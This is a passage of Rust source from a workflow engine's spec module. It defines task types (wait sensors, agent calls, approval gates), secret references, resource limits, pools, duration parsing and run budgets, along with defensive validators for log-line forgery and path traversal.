    pub fn method(&self) -> String {
        self.method.as_deref().map_or("DELETE".into(), |m| m.trim().to_ascii_uppercase())
    }
}

/// The verbs `defer.http.cancel.method` may name.
pub const CANCEL_METHODS: [&str; 4] = ["DELETE", "POST", "PUT", "PATCH"];

/// The `{{ handle }}` placeholder a `defer.http` URL may carry.
pub const HANDLE_PLACEHOLDER: &str = "{{ handle }}";

/// How much of `error_from`'s extraction reaches the task's output.
///
/// A status document's error field is sometimes a sentence and sometimes a
/// paged stack trace, and the task's `output` column is appended to with no cap
/// anywhere on the write path — so the bound has to be applied here, before the
/// text is handed over, rather than checked afterwards.
pub const MAX_EXTERNAL_ERROR_BYTES: usize = 2048;

/// Default seconds between polls of a deferred task's remote job.
///
/// Thirty, matching `wait: { url: … }`'s `WAIT_POLL_SECS` default rather than
/// inventing a second cadence. Fast enough that a short job does not sit
/// resolved-but-unnoticed for minutes; slow enough that a few hundred parked
/// rows do not become a rate-limit incident against one vendor endpoint.
pub const DEFAULT_DEFER_POLL_SECS: u64 = 30;

fn default_defer_poll_secs() -> u64 {
    DEFAULT_DEFER_POLL_SECS
}

/// What a deferred task's submit prints to hand the engine its remote handle.
///
/// The **last** matching line wins, so a step may log freely before it: a step
/// that emits progress and then the handle is the normal shape, and a first-
/// match rule would make any earlier mention of the prefix in a log line — a
/// retried submit echoing its previous output, say — silently become the
/// handle.
pub const HANDLE_PREFIX: &str = "dagron::handle=";

/// The remote handle a deferred submit declared, if it declared one.
///
/// Trimmed, and empty is `None`: a step that printed the prefix with nothing
/// after it has not named a job, and parking on an empty handle would produce
/// a row no sweep can ever resolve.
pub fn parse_handle(output: &str) -> Option<String> {
    output
        .lines()
        .rev()
        .find_map(|l| l.trim().strip_prefix(HANDLE_PREFIX))
        .map(str::trim)
        .filter(|h| !h.is_empty())
        .map(str::to_string)
}

/// The largest `repeat.delay_secs` accepted (one year). Validation rejects a
/// larger delay at submit, and [`delayed_retry_at`] clamps to it — a backoff
/// past this is a typo, and a truly enormous one would otherwise panic
/// `chrono::TimeDelta::seconds`.
pub const MAX_REPEAT_DELAY_SECS: u64 = 365 * 24 * 60 * 60;

/// An RFC-3339 timestamp `delay_secs` from now, computed without panicking.
///
/// `chrono::TimeDelta::seconds` panics past ~`i64::MAX / 1000`, and even a valid
/// but enormous delta can overflow `DateTime` addition. `delay_secs` originates
/// in a user's `repeat.delay_secs`, so both are reachable from a spec. The value
/// is clamped to [`MAX_REPEAT_DELAY_SECS`] (validation already rejects larger
/// ones at submit; this guards any row that predates that check) and the
/// addition is checked, so the worst case is a slightly-too-soon retry rather
/// than a crashed reconcile tick.
pub fn delayed_retry_at(delay_secs: u64) -> String {
    let secs = delay_secs.min(MAX_REPEAT_DELAY_SECS) as i64;
    let now = chrono::Utc::now();
    chrono::TimeDelta::try_seconds(secs)
        .and_then(|d| now.checked_add_signed(d))
        .unwrap_or(now)
        .to_rfc3339()
}

/// `wait:` — a deferrable time sensor for a `type: wait` task (fast-win #27 —
/// Airflow deferrable time sensors / Argo suspend-with-duration). Exactly one of
/// `for` (a relative duration like `30s`/`5m`/`2h`, anchored when the task is
/// reached) or `until` (an absolute RFC-3339 instant) must be set. The task
/// holds no worker slot while it waits; the reconcile loop resolves it (success)
/// once the deadline passes.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct WaitSpec {
    /// Relative duration to wait, anchored when the task is reached.
    #[serde(default, rename = "for", skip_serializing_if = "Option::is_none")]
    pub wait_for: Option<String>,
    /// Absolute RFC-3339 instant to wait until.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub until: Option<String>,
    /// HTTP(S) endpoint to poll — an HTTP sensor. The task parks and the engine
    /// GETs this URL on a fixed interval (`WAIT_POLL_SECS`, default 15 s),
    /// succeeding when it returns a 2xx (Airflow HttpSensor). Bounded by the
    /// run's `run_timeout_secs`. Exactly one of `for` / `until` / `url` /
    /// `dataset` is set.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub url: Option<String>,
    /// Dataset to wait on — a **dataset sensor** (Dagster asset sensor /
    /// Airflow dataset-condition). The task parks holding no worker slot and
    /// succeeds when the named dataset records an update **after** the park
    /// (a `produces:` task succeeded, or — feature-gated — an external dataset
    /// event was posted). Updates already in the ledger at park time do not
    /// count: the sensor waits for *fresh* data, not any data.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dataset: Option<String>,
}

/// `agent:` — what a `type: agent` task asks of an agent: a message to the
/// conversation `key` names, made for it where the agent has none of that key
/// (`dagron_core::conversation`). The message is the payload the handler is
/// given, as written, with `{{ params.* }}` and `{{ item }}` resolved in its
/// strings; the handler's return value for its turn is the task's output, and
/// a handler that raised fails the task with why.
///
/// A conversation is served by a worker over the runner protocol, which the
/// Postgres build has: an engine on SQLite fails the task, saying so.
#[derive(Debug, Clone, PartialEq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct AgentCall {
    /// The agent: `[a-z0-9_-]`, at most 58.
    pub name: String,
    /// The conversation's key: the same key, the same conversation, so a
    /// workflow run after run can keep talking to one. Without one, each
    /// attempt of the task starts a conversation of its own.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub key: Option<String>,
    /// The message: any JSON, at most the inbox's 64 KiB.
    pub message: serde_json::Value,
}

impl AgentCall {
    /// `{{ … }}` resolved in the key and in every string of the message.
    pub fn substituted(&self, ctx: &BTreeMap<String, String>) -> AgentCall {
        AgentCall {
            name: self.name.clone(),
            key: self.key.as_deref().map(|k| crate::expand::substitute(k, ctx)),
            message: crate::expand::substitute_json(&self.message, ctx),
        }
    }
}

/// `cache:` — result memoization for a task (fast-win #22). A successful run
/// records its output under `(workflow, task, key)`; a later task with the same
/// resolved `key` reuses that output and does not execute. `key` is a template
/// resolved at expansion (so it can reference `{{ params.* }}` /
/// `{{ scheduled_time }}`), making repeated/backfilled runs hit the cache.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct CacheSpec {
    /// Cache key template. Two task runs whose resolved keys match share a result.
    pub key: String,
    /// Maximum age (seconds) of a cached entry; an older entry misses and the
    /// task re-runs. `None` = the entry never expires.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub max_age_secs: Option<u64>,
}

/// A single environment variable for a task container. Either a literal `value`
/// or a `value_from` secret reference resolved at dispatch (never persisted
/// resolved). Omitting `value` defaults it to empty (used with `value_from`).
/// When an executor fetches a task's image (`image_pull_policy`), in
/// Kubernetes' three words, written as the rest of a task is:
/// `if_not_present`, `always`, `never`.
///
/// - `if_not_present`: pulled when the host does not hold it. What the Docker
///   executor does for a task that states no policy.
/// - `always`: pulled before every attempt, so a tag that has moved runs as
///   what it now names. An attempt whose pull fails does not run on what the
///   host already holds.
/// - `never`: never pulled. An attempt on a host that does not hold the image
///   fails, saying so.
///
/// On Kubernetes it is the pod's `imagePullPolicy`, and the kubelet acts on
/// it; a task that states none leaves the kubelet its own default. The local
/// executor runs no image, and ignores it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ImagePullPolicy {
    IfNotPresent,
    Always,
    Never,
}

impl ImagePullPolicy {
    /// As a task writes it.
    pub fn as_str(self) -> &'static str {
        match self {
            ImagePullPolicy::IfNotPresent => "if_not_present",
            ImagePullPolicy::Always => "always",
            ImagePullPolicy::Never => "never",
        }
    }

    /// As a pod's `imagePullPolicy` writes it.
    pub fn as_kubernetes(self) -> &'static str {
        match self {
            ImagePullPolicy::IfNotPresent => "IfNotPresent",
            ImagePullPolicy::Always => "Always",
            ImagePullPolicy::Never => "Never",
        }
    }
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct EnvVar {
    pub name: String,
    #[serde(default)]
    pub value: String,
    /// Resolve this variable's value from a secret at dispatch instead of storing
    /// it inline — so a credential never lands in the workflow spec or the
    /// datastore. See [`SecretRef`].
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub value_from: Option<SecretRef>,
}

/// A reference to an external secret (`value_from: { secret: NAME }`). The
/// resolver (in `dagron-executor`) reads `DAGRON_SECRET_<NAME>` from the engine
/// process environment, or a file `<DAGRON_SECRETS_DIR>/<NAME>` (the SOPS /
/// External-Secrets-Operator mount convention) — whichever is configured.
#[derive(Debug, Clone, Default, Deserialize, Serialize)]
pub struct SecretRef {
    pub secret: String,
    /// **Its environment's alone, and empty where it has none of the name**:
    /// the task's environment is read, and never the engine's own store, and
    /// a secret the environment does not hold (or an environment not made)
    /// is the empty string rather than a failed task. A workflow file's
    /// `secrets.NAME` is read so, as GitHub reads an undefined secret: a
    /// repository's secrets are its environment's, and no repository reads
    /// the engine's by naming one. Unset: the secret has to be there.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub optional: bool,
}

/// A variable a task is given from what an earlier task of its run came to
/// (`env_from: [{ name: BUILT, task: build, read: last_line }]`): the
/// earlier task's status, or the last line it printed. It is how one task
/// hands a value to another.
///
/// The engine reads it when the task is claimed, so a rerun reads what the
/// earlier task came to then. Nothing of it is a template: the task it names
/// and what is read of it are written, and the value becomes a variable's
/// value and is read as nothing else. That is the difference from a
/// `{{ tasks.x.output }}` in a `when:`, which is filled into text; a
/// variable is given the whole of what it is given.
///
/// The task it names is one this task depends on, so that what is read is
/// there to read.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct EnvFrom {
    /// The variable's name.
    pub name: String,
    /// The earlier task, by its name in the run.
    pub task: String,
    /// What of it the variable is given.
    pub read: Read,
}

/// What a variable is given of an earlier task ([`EnvFrom`]).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Read {
    /// Its status as the run has it: `succeeded`, `failed`, `skipped`,
    /// `cancelled`. A task that runs whatever became of the ones before it
    /// (`trigger_rule: all_done`) can read which it was.
    Status,
    /// The last line it printed that is not empty, without its line ending:
    /// [`last_line`]. Empty for a task that printed nothing. A line longer
    /// than [`LAST_LINE_MAX`] fails the task that reads it, and says so.
    LastLine,
}

/// The most variables a task may be given from earlier tasks.
pub const MAX_ENV_FROM: usize = 256;

/// The longest last line a task hands on, in bytes. A variable's value is an
/// argument of the kernel's (128 KiB at most on Linux) and a field of a pod's
/// spec, and a task is given several.
pub const LAST_LINE_MAX: usize = 32 * 1024;

/// The most a task is given from earlier tasks, all its `env_from` values
/// together, in bytes. A process's arguments and variables share one
/// allowance (2 MiB on Linux by default), and a pod's spec is held whole by
/// the cluster's store.
pub const ENV_FROM_MAX: usize = 256 * 1024;

/// The last line of `output` that is not empty, without its line ending.
/// What an executor keeps of what a task printed is every line of it, of
/// both streams where the executor cannot tell them apart: the last line is
/// the one thing of it that a task can be sure is its own last word.
pub fn last_line(output: &str) -> &str {
    output
        .lines()
        .rev()
        .map(|line| line.trim_end_matches('\r'))
        .find(|line| !line.trim().is_empty())
        .unwrap_or("")
}

/// What is wrong with a task's `env_from`, if anything.
fn env_from_refusal(task: &TaskSpec) -> Option<String> {
    if task.env_from.len() > MAX_ENV_FROM {
        return Some(format!(
            "has {} entries, and a task may have {MAX_ENV_FROM}",
            task.env_from.len()
        ));
    }
    let mut seen = std::collections::BTreeSet::new();
    for from in &task.env_from {
        if !crate::service::is_variable(&from.name) {
            return Some(format!("{:?} is not a variable's name", from.name));
        }
        if !seen.insert(from.name.as_str()) || task.env.iter().any(|e| e.name == from.name) {
            return Some(format!(
                "{} is set twice: by `env_from`, and again or by `env`",
                from.name
            ));
        }
        if !task.depends_on.contains(&from.task) {
            // A task that was fanned out, or a call of a template with more
            // than one last task, is several tasks here, each named after
            // it: the name as it was written is none of them, though the
            // task does depend on it.
            let under = format!("{}.", from.task);
            let became: Vec<&str> = task
                .depends_on
                .iter()
                .filter(|dep| dep.starts_with(&under))
                .map(String::as_str)
                .collect();
            if let Some(first) = became.first() {
                return Some(format!(
                    "{} reads task '{}', which is {} tasks in this run ('{first}'{}): a \
                     variable is given from one task. Name the one it reads, or iterate what \
                     they printed with `with_output_of:`",
                    from.name,
                    from.task,
                    became.len(),
                    if became.len() > 1 { ", …" } else { "" }
                ));
            }
            return Some(format!(
                "{} reads task '{}', which this task does not depend on: add it to depends_on",
                from.name, from.task
            ));
        }
    }
    None
}

/// Kubernetes-style resource requests/limits (e.g. `cpu: "250m"`, `memory:
/// "512Mi"`). Both maps are optional; whatever is present is copied verbatim onto
/// the task pod container's `resources` block. `gpu:` is accelerator sugar —
/// see [`GpuRequest`].
#[derive(Debug, Clone, Default, Deserialize, Serialize)]
pub struct ResourceRequirements {
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub requests: BTreeMap<String, String>,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub limits: BTreeMap<String, String>,
    /// GPU sugar: `resources: { gpu: { count: 1 } }` instead of hand-writing
    /// the vendor's extended-resource key into `limits`. Expanded by
    /// [`ResourceRequirements::effective_limits`]; an explicit `limits` entry
    /// for the same key wins, so specs that already spell it out are unchanged.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub gpu: Option<GpuRequest>,
}

/// Accelerator request for a task (`resources.gpu`). Kubernetes schedules GPUs
/// as *extended resources* — an opaque counted key in the container's `limits`
/// (requests are implied equal for extended resources) — so this expands to
/// `limits["<resource>"] = "<count>"`. Combine with `runner_class` (e.g.
/// `spot-gpu` vs `ondemand-gpu` pools) to route the task to schedulers fronting
/// the right accelerator capacity.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct GpuRequest {
    /// Number of devices (≥ 1). Fractional/MIG slicing is the device plugin's
    /// concern, not dagron's — name the sliced resource via `resource` instead.
    pub count: u32,
    /// Extended-resource key advertising the accelerator. Default
    /// `nvidia.com/gpu`; set e.g. `amd.com/gpu`, `google.com/tpu`, or a MIG
    /// profile key like `nvidia.com/mig-1g.5gb`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub resource: Option<String>,
}

/// The default accelerator extended-resource key (`resources.gpu.resource`).
pub const DEFAULT_GPU_RESOURCE: &str = "nvidia.com/gpu";

impl ResourceRequirements {
    /// `limits` with the `gpu:` sugar folded in. An explicit `limits` entry for
    /// the same key wins over the sugar (a spec that spells both is taken at
    /// its word); with no `gpu:` this is exactly `limits`.
    pub fn effective_limits(&self) -> BTreeMap<String, String> {
        let mut limits = self.limits.clone();
        if let Some(gpu) = &self.gpu {
            let key = gpu.resource.as_deref().unwrap_or(DEFAULT_GPU_RESOURCE);
            limits
                .entry(key.to_string())
                .or_insert_with(|| gpu.count.to_string());
        }
        limits
    }
}

fn default_max_attempts() -> u32 {
    1
}

/// `skip_serializing_if` helper for a `bool` field defaulting to `false`.
fn is_false(b: &bool) -> bool {
    !*b
}

/// Valid `hook:` values.
pub const HOOK_KINDS: &[&str] = &["on_exit", "on_failure"];

/// Valid `type:` values. `task` (the default) is an ordinary command task;
/// `approval` is a human approval gate (#19); `workflow` triggers a registered
/// sub-workflow and waits for it (#23); `wait` is a deferrable time sensor that
/// parks with no worker until a deadline (#27).
pub const TASK_KINDS: &[&str] = &["task", "approval", "workflow", "wait", "agent"];

/// Valid `approval_on_timeout:` values.
pub const APPROVAL_TIMEOUT_ACTIONS: &[&str] = &["approve", "reject"];

/// Longest `approval_message` / decision comment accepted, in characters.
pub const APPROVAL_TEXT_MAX: usize = 2000;

/// Most artifacts one gate may ask its approver to read.
pub const APPROVAL_SHOW_MAX: usize = 16;

/// Most entries one gate's `approvers:` may list.
pub const APPROVERS_MAX: usize = 64;

/// Check one `approvers:` entry: a non-empty identity or `group:<name>`, with no
/// whitespace or control characters (an identity that cannot match anything is
/// a typo, and a gate nobody can open is a run stuck until its timeout).
pub fn validate_approver(entry: &str) -> Result<(), String> {
    let name = entry.strip_prefix("group:").unwrap_or(entry);
    if name.is_empty()
        || entry.chars().count() > 254
        || entry.chars().any(|c| c.is_whitespace() || c.is_control())
    {
        return Err(format!(
            "invalid approvers entry '{entry}'; expected an email/subject or 'group:<name>'"
        ));
    }
    Ok(())
}

/// The log line(s) a decided approval gate carries, so the decision shows up in
/// the run's merged log beside the tasks around it. `output` stays the bare
/// `approved` / `rejected` that `when:` conditions read; this goes in `log`.
///
/// The log is read line by line, so free text must not be able to start a line of its own:
/// a comment of `"ok\nrejected by mallory at ..."` would otherwise put a second, forged
/// verdict in the run log beside the real one. Line breaks in the comment and in the decider's
/// name are therefore written as the visible escapes `\n` / `\r` (nothing is dropped, so a
/// reader can still see the comment had several lines). The stored `decision_comment` keeps
/// the original text; only this rendering is escaped.
pub fn approval_log(approve: bool, decided_by: Option<&str>, comment: Option<&str>, at: &str) -> String {
    fn one_line(s: &str) -> String {
        s.replace('\r', "\\r").replace('\n', "\\n")
    }
    let verb = if approve { "approved" } else { "rejected" };
    let mut s = format!("{verb} by {} at {at}", one_line(decided_by.unwrap_or("unknown")));
    if let Some(c) = comment.map(str::trim).filter(|c| !c.is_empty()) {
        s.push_str("\ncomment: ");
        s.push_str(&one_line(c));
    }
    s
}

/// Whether a caller may decide a gate whose `approvers:` is `approvers`. An
/// empty list admits everyone (the pre-`approvers` behaviour).
pub fn approver_permits(approvers: &[String], email: &str, sub: &str, groups: &[String]) -> bool {
    approvers.is_empty()
        || approvers.iter().any(|a| match a.strip_prefix("group:") {
            Some(g) => groups.iter().any(|x| x.eq_ignore_ascii_case(g)),
            None => {
                (!email.is_empty() && a.eq_ignore_ascii_case(email))
                    || (!sub.is_empty() && a.eq_ignore_ascii_case(sub))
            }
        })
}

/// Check one `approval_show:` entry: exactly `<task>/<name>`, both non-empty,
/// and nothing that could climb out of the run's artifact directory. Shared
/// with the API's mirror validation so a gate saved through either path is
/// held to the same rule.
pub fn validate_approval_show(entry: &str) -> Result<(), String> {
    let mut parts = entry.split('/');
    let (task, name, rest) = (parts.next(), parts.next(), parts.next());
    let ok = |s: &str| {
        !s.is_empty() && s != "." && s != ".." && !s.contains('\\') && !s.chars().any(char::is_control)
    };
    match (task, name, rest) {
        (Some(t), Some(n), None) if ok(t) && ok(n) => Ok(()),
        _ => Err(format!(
            "invalid approval_show entry '{entry}'; expected '<task>/<name>' (e.g. 'plan/plan.txt')"
        )),
    }
}

impl TaskSpec {
    /// Whether this task is a `type: approval` human gate (#19).
    pub fn is_approval(&self) -> bool {
        self.task_type.as_deref() == Some("approval")
    }
    /// Whether this task is a `type: workflow` sub-workflow trigger (#23).
    pub fn is_workflow(&self) -> bool {
        self.task_type.as_deref() == Some("workflow")
    }
    /// Whether this task is a `type: wait` deferrable time sensor (#27).
    pub fn is_wait(&self) -> bool {
        self.task_type.as_deref() == Some("wait")
    }
    /// Whether this task is a `type: agent` message to a conversation.
    pub fn is_agent(&self) -> bool {
        self.task_type.as_deref() == Some("agent")
    }
    /// Whether the engine itself does this task, with no command and no
    /// container: an approval, a sub-workflow trigger, a wait sensor, a
    /// message to an agent.
    pub fn runs_no_command(&self) -> bool {
        self.is_approval() || self.is_workflow() || self.is_wait() || self.is_agent()
    }
}

/// The runner class tasks belong to when neither the task nor the DAG names one.
/// Schedulers with no `RUNNER_CLASSES` restriction claim every class, so a
/// deployment that never segments its runners behaves exactly as before.
pub const DEFAULT_RUNNER_CLASS: &str = "default";

/// Validate a `runner_class` name: lowercase `[a-z0-9_-]`, 1–64 chars, and not
/// the reserved `"other"`. Strict on purpose — the name becomes a claim-path
/// SQL filter value, a Helm pool name, and (k8s) part of label values, so one
/// conservative charset serves all three; `"other"` is the metrics tail bucket
/// (`scheduler_ready_*_by_class`), so a real class by that name would collide
/// with the aggregated series.
pub fn validate_runner_class(name: &str) -> Result<()> {
    if name.is_empty() || name.len() > 64 {
        bail!("runner_class must be 1-64 characters, got {} ('{}')", name.len(), name);
    }
    if !name.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-' || c == '_') {
        bail!("runner_class '{name}' may only contain [a-z0-9_-]");
    }
    if name == "other" {
        bail!("runner_class 'other' is reserved (it is the metrics tail bucket)");
    }
    Ok(())
}

/// Validate a workflow `tag`: `[A-Za-z0-9_.-]`, 1–64 chars — URL-safe (it becomes
/// a `?tag=` filter value) and label-friendly (mixed case + dots allowed).
pub fn validate_tag(tag: &str) -> Result<()> {
    if tag.is_empty() || tag.len() > 64 {
        bail!("tag must be 1-64 characters, got {} ('{}')", tag.len(), tag);
    }
    if !tag.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.') {
        bail!("tag '{tag}' may only contain [A-Za-z0-9_.-]");
    }
    Ok(())
}

/// Named concurrency pools, as an operator sets them (`POOLS=etl:4,db:2`):
/// each pool's name and how many of its tasks may run at once (#21). Names are
/// validated as the spec's are; a slot count that is not a whole number of at
/// least 1, an entry with none, or a pool named twice is an error, never a
/// limit silently ignored. Empty: no pools.
///
/// Read by the engine as it starts, and by dagron-api for the claims it makes
/// for remote runners, which count against the same pools.
pub fn parse_pools(raw: &str) -> anyhow::Result<std::collections::BTreeMap<String, i64>> {
    let mut m = std::collections::BTreeMap::new();
    for entry in raw.split(',').map(str::trim).filter(|s| !s.is_empty()) {
        let (name, slots) = entry
            .split_once(':')
            .ok_or_else(|| anyhow::anyhow!("invalid POOLS entry '{entry}': expected name:slots"))?;
        let name = name.trim();
        validate_pool(name).map_err(|e| anyhow::anyhow!("invalid POOLS entry: {e}"))?;
        let slots: i64 = slots
            .trim()
            .parse()
            .map_err(|_| anyhow::anyhow!("invalid POOLS slots for '{name}': '{slots}'"))?;
        if slots < 1 {
            anyhow::bail!("POOLS slots for '{name}' must be >= 1, got {slots}");
        }
        // Every other malformed POOLS input is an error; a silently-overwritten
        // duplicate would be the odd one out.
        if let Some(prev) = m.insert(name.to_string(), slots) {
            anyhow::bail!(
                "duplicate POOLS entry for '{name}' (slots {prev} then {slots}) — declare each pool once"
            );
        }
    }
    Ok(m)
}

/// Validate a `pool` name: lowercase `[a-z0-9_-]`, 1–64 chars — the same
/// conservative charset as [`validate_runner_class`]. Strict on purpose: the
/// name becomes a claim-path SQL filter value and is matched against the
/// comma-delimited "exhausted pools" set in the SQLite claim, so a comma (or
/// other delimiter) in a name must be impossible.
pub fn validate_pool(name: &str) -> Result<()> {
    if name.is_empty() || name.len() > 64 {
        bail!("pool must be 1-64 characters, got {} ('{}')", name.len(), name);
    }
    if !name.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-' || c == '_') {
        bail!("pool '{name}' may only contain [a-z0-9_-]");
    }
    Ok(())
}

/// Validate a **dataset URI** (`produces:` / `on_datasets:` / `wait.dataset`):
/// 1–512 chars, no whitespace or control characters. Deliberately loose beyond
/// that — a dataset name is an opaque identity (`s3://lake/orders`,
/// `postgres://warehouse/public.orders`, `dataset://daily-report`), matched by
/// exact string equality like Airflow dataset URIs; dagron never dereferences
/// it. Whitespace is banned so a URI can never be mistaken for two, and the
/// length cap keeps the registry's key sane.
pub fn validate_dataset_uri(uri: &str) -> Result<()> {
    if uri.is_empty() || uri.len() > 512 {
        bail!("dataset URI must be 1-512 characters, got {} ('{uri}')", uri.len());
    }
    if uri.chars().any(|c| c.is_whitespace() || c.is_control()) {
        bail!("dataset URI '{uri}' must not contain whitespace or control characters");
    }
    Ok(())
}

/// Extract a raw spec's dataset subscriptions — `(on_datasets, mode)` — without
/// full template expansion or graph validation. The engine's dataset-trigger
/// sweep calls this per registered workflow to keep `dataset_triggers` rows in
/// sync cheaply; the full [`DagGraph::from_yaml_with_params`] pipeline (and its
/// validation) still runs at fire time. `Ok(None)` = the spec subscribes to
/// nothing; an error = it does not parse here, which in a rolling upgrade
/// may be a spec a newer engine reads, and is not the same thing. Mode
/// defaults to `"any"`.
pub fn dataset_subscriptions(yaml: &str) -> Result<Option<(Vec<String>, String)>> {
    let spec: DagSpec = serde_yaml::from_str(yaml)?;
    if spec.on_datasets.is_empty() {
        return Ok(None);
    }
    let mode = spec.datasets_mode.unwrap_or_else(|| "any".to_string());
    Ok(Some((spec.on_datasets, mode)))
}

/// A soft SLA deadline (`deadline:` block). See [`DagSpec::deadline`].
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct DeadlineSpec {
    /// Duration after the run starts, e.g. `"45m"`, `"2h"`, `"90s"`, or a bare
    /// number of seconds. Parsed by [`parse_duration_secs`].
    #[serde(rename = "in")]
    pub within: String,
}

/// Parse a duration like `"45m"` / `"2h"` / `"90s"` / `"1d"` (or a bare number of
/// seconds) into seconds. Errors on a malformed or zero duration.
pub fn parse_duration_secs(s: &str) -> Result<u64> {
    let s = s.trim();
    if s.is_empty() {
        bail!("empty duration");
    }
    let (num, mult) = match s.chars().last().unwrap() {
        's' => (&s[..s.len() - 1], 1u64),
        'm' => (&s[..s.len() - 1], 60),
        'h' => (&s[..s.len() - 1], 3600),
        'd' => (&s[..s.len() - 1], 86_400),
        _ => (s, 1),
    };
    let n: u64 = num
        .trim()
        .parse()
        .map_err(|_| anyhow::anyhow!("invalid duration '{s}' (use e.g. 45m, 2h, 90s, or seconds)"))?;
    if n == 0 {
        bail!("duration '{s}' must be greater than zero");
    }
    // Reject overflow rather than saturating to u64::MAX, so a fat-fingered value
    // fails validation instead of silently becoming "forever".
    n.checked_mul(mult)
        .ok_or_else(|| anyhow::anyhow!("duration '{s}' is too large"))
}

/// A reusable sub-DAG that tasks can `template:`-call. Declared under
/// `DagSpec.templates`; its own `parameters` provide defaults that a caller's
/// `arguments` override.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct TemplateSpec {
    pub name: String,
    /// Default parameter values for the template, overridable per call via
    /// `arguments`. Referenced inside the template's tasks as `{{ name }}`.
    #[serde(default)]
    pub parameters: BTreeMap<String, String>,
    pub tasks: Vec<TaskSpec>,
}

/// A run's declared resource ceiling (`budget:` on the spec).
///
/// **Every field here is arithmetic on numbers already known at run creation,
/// and that is a statement about the data rather than about ambition.**
/// What is asked for is a "spend/token/task budget per run". A task count is
/// exact and knowable at creation — dagron expands `with_items` fan-out and
/// templates at submit, so the number of rows a run will insert is already
/// decided before anything runs.
///
/// Spend is not, and this struct still refuses to pretend otherwise. Nothing in
/// the engine meters currency against a run, so a `spend:` field — a cap on
/// what a run *actually costs* — would be a promise with no measurement behind
/// it, which is worse than no field. That decision stands.
///
/// Model tokens are measured, where the build keeps the meter
/// ([`RunBudget::tokens`]): each task reports what it spent, and a task that
/// says what it may spend reserves it before it is dispatched.
///
/// [`RunBudget::external_cost`] is **not** that field, and the distinction is
/// the whole reason it can exist. It caps a sum of costs the **author
/// declared** on their own tasks ([`DeferSpec::cost`], default 1), so the
/// engine's arithmetic is exact and the only estimate in the system is one a
/// human wrote down deliberately. Declared, never measured. Reconciling a
/// vendor's real invoice back to the run that caused it is a different
/// capability — see `external_cost_attribution`.
#[derive(Debug, Clone, Default, Deserialize, Serialize, PartialEq, Eq)]
pub struct RunBudget {
    /// Maximum tasks this run may create. `None` = no cap. Must be >= 1.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tasks: Option<u32>,
    /// Ceiling on the **declared** cost of this run's external work: the sum of
    /// [`DeferSpec::cost`] over every deferred task the expanded graph will
    /// create. `None` = no cap. Must be >= 1.
    ///
    /// Checked at run creation, like `tasks` and for the same reason — after
    /// expansion the sum is exact, so a run that would break its ceiling is
    /// refused before a single remote job is submitted rather than killed
    /// halfway through with cluster-hours already spent.
    ///
    /// This is the bound that `tasks` cannot express. A run of 1000 `echo`
    /// tasks and a run of 1000 Spark submits are the same number to `tasks:`
    /// and wildly different to whoever pays for the cluster.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub external_cost: Option<u64>,
    /// Reconcile each external job's **actual** vendor cost back to the run,
    /// workflow and team that launched it. Not in this build — validation
    /// refuses it with a signpost naming the open path.
    ///
    /// Declared in the open struct on purpose. `DagSpec` carries no
    /// `deny_unknown_fields`, so serde would silently drop an unrecognised key:
    /// a workflow written against a build that has attribution would validate
    /// clean here, run, and quietly account nothing. A refusal is louder than a
    /// drop.
    #[serde(default, skip_serializing_if = "is_false")]
    pub external_cost_attribution: bool,
    /// Ceiling on the model tokens this run, and the runs it starts
    /// (`type: workflow`, a loop's turns), may spend. `None` = no cap. Must be
    /// >= 1.
    ///
    /// Held at dispatch, not at creation: what a model call costs is known
    /// only once it returns. A task that names `tokens:` reserves that many
    /// against this budget and every budget above it before it is
    /// dispatched, and its reservation becomes what it reports it spent when
    /// it ends; one that reports nothing is taken to have spent all it
    /// reserved. So spent and reserved together never pass the budget, and
    /// a run stays within it as long as no task spends more than it
    /// reserved. A task the budget cannot fit waits while reservations are
    /// out, and fails, saying so, once what was spent leaves it no room.
    ///
    /// The meter is the enterprise build's ([`crate::tokens`]); this build
    /// refuses the field rather than letting a run go unmetered.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tokens: Option<u64>,
}

/// Constraints on one top-level workflow parameter (`param_schema:`).
///
/// A separate block rather than a richer `parameters:` value, so every existing
/// `parameters: { name: default }` spec keeps parsing and behaving unchanged.
/// An empty value counts as "not supplied": `required` rejects it, the other
/// rules skip it.
#[derive(Debug, Clone, Default, Deserialize, Serialize, PartialEq, Eq)]
pub struct ParamRule {
    /// The final value must be non-empty. Checked when a run is triggered, not
    /// when the workflow is saved, so a required parameter may have no default.
    #[serde(default, skip_serializing_if = "is_false")]
    pub required: bool,
    /// The value must be exactly one of these.
    #[serde(default, rename = "enum", skip_serializing_if = "Vec::is_empty")]
    pub choices: Vec<String>,
    /// A regular expression the **whole** value must match.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pattern: Option<String>,
    /// Shown to whoever triggers the run; the engine ignores it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    /// What the value is read as: `string` (the default, and what every
